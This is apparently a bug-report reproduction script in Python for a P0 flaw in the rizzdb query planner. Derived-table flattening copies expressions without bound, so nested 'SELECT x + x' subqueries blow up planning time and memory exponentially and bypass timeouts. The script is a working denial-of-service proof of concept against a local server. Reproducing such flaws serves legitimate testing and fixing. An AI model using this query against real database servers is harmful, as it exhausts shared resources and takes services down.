# P0: derived-table flattening (rizzdb-query subquery/flatten.rs substitute) clones the inner
# projection expression into every outer reference without any size/height bound. Each level
# doubles the expression: SELECT x + x AS x FROM (SELECT x + x AS x FROM (...)). Planning time
# and memory grow as 2^levels, outside the query memory budget and statement timeout.
# Usage: python3 repro_flatten_exponential.py <levels> [port]
import sys, time, psycopg
lv=int(sys.argv[1]); port=sys.argv[2] if len(sys.argv)>2 else "55430"
s="(SELECT 1 AS x FROM k WHERE id = 1)"
for _ in range(lv): s=f"(SELECT x + x AS x FROM {s} d)"
q="SELECT x FROM "+s+" z"
dsn=f"host=127.0.0.1 port={port} user=u password=p dbname=postgres"
with psycopg.connect(dsn, autocommit=True) as c:
    c.execute("create table if not exists k(id int primary key, x int, y int)")
    c.execute("insert into k values (1,1,1) on conflict do nothing")
t=time.time()
try:
    with psycopg.connect(dsn, autocommit=True) as c:
        print(c.execute(q).fetchall())
except Exception as e: print("ERR", type(e).__name__, str(e)[:200])
print(f"elapsed {time.time()-t:.2f}s")
